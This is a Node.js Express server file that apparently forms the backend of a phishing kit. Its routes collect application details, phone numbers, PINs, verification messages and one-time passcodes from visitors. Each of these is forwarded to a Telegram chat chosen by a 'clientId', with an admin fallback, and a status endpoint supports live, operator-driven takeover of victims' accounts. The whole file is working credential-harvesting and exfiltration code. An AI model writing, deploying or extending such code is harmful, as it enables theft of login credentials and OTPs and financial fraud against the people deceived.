// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true })); 
app.use(express.static(path.join(__dirname)));

// --- SERVE THE WEBSITE ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/apply/:clientId', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

// --- API ROUTES ---
app.post('/api/apply', async (req, res) => {
    try {
        const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000).toString();
        const { clientId, ...data } = req.body || {};
        
        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID; // Fallback
        console.log(`\n📥 NEW APPLICATION RECEIVED`);
        console.log(`🔍 Looking for Client ID in URL: ${clientId || "NONE (Defaulting to Admin)"}`);
        
        if (clientId) {
            const client = await db.getClient(clientId);
            if (client) {
                targetChatId = client.chatId;
                console.log(`✅ Client found in Database! Routing to: ${targetChatId}`);
            } else {
                console.log(`❌ Client NOT found in Database. Falling back to Admin: ${targetChatId}`);
            }
        }

        await db.createSession(sessionId, clientId || "default_client", data);

        if (targetChatId) {
            try { await telegram.sendApplicationToTelegram(targetChatId, sessionId, data); } catch (err) { console.log("❌ Telegram Error:", err.message); }
        }
        res.json({ success: true, sessionId });
    } catch (error) {
        console.log("❌ 500 ERROR IN /api/apply:", error);
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/login', async (req, res) => {
    try {
        const { sessionId, phone, pin } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        console.log(`🔑 PIN RECEIVED. Routing to Chat ID: ${targetChatId}`);

        await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });
        if (targetChatId) {
            try { await telegram.sendPinToTelegram(targetChatId, sessionId, { phone, pin }); } catch (err) { console.log("❌ Telegram Error:", err.message); }
        }
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/verification', async (req, res) => {
    try {
        const { sessionId, verificationMsg } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        console.log(`✉️ VERIFICATION MESSAGE RECEIVED. Routing to Chat ID: ${targetChatId}`);

        await db.updateSessionData(sessionId, { status: 'PENDING_VERIFICATION', verificationMsg });
        if (targetChatId) {
            try { await telegram.sendVerificationToTelegram(targetChatId, sessionId, { phone: session.phone, verificationMsg }); } catch (err) { console.log("❌ Telegram Error:", err.message); }
        }
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        console.log(`🔢 OTP RECEIVED. Routing to Chat ID: ${targetChatId}`);

        await db.updateSessionData(sessionId, { status: 'PENDING_OTP', otp });
        if (targetChatId) {
            try { await telegram.sendOtpToTelegram(targetChatId, sessionId, { phone: session.phone, otp }); } catch (err) { console.log("❌ Telegram Error:", err.message); }
        }
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

app.get('/api/status/:sessionId', async (req, res) => {
    const session = await db.getSession(req.params.sessionId);
    if (!session) return res.status(404).json({ error: "Session not found" });
    res.json({ status: session.status });
});

// --- TELEGRAM WEBHOOK (FOR RENDER) ---
app.post('/webhook', (req, res) => {
    telegram.processUpdate(req.body);
    res.sendStatus(200);
});

// --- START SERVER ---
const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`Server running at http://localhost:${PORT}`);
    
    if (process.env.RENDER_EXTERNAL_URL) {
        const webhookUrl = `${process.env.RENDER_EXTERNAL_URL}/webhook`;
        try {
            await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/setWebhook?url=${webhookUrl}`);
            console.log(`✅ Webhook set to: ${webhookUrl}`);
        } catch (error) { console.error(error.message); }
    } else {
        telegram.startPolling();
    }
});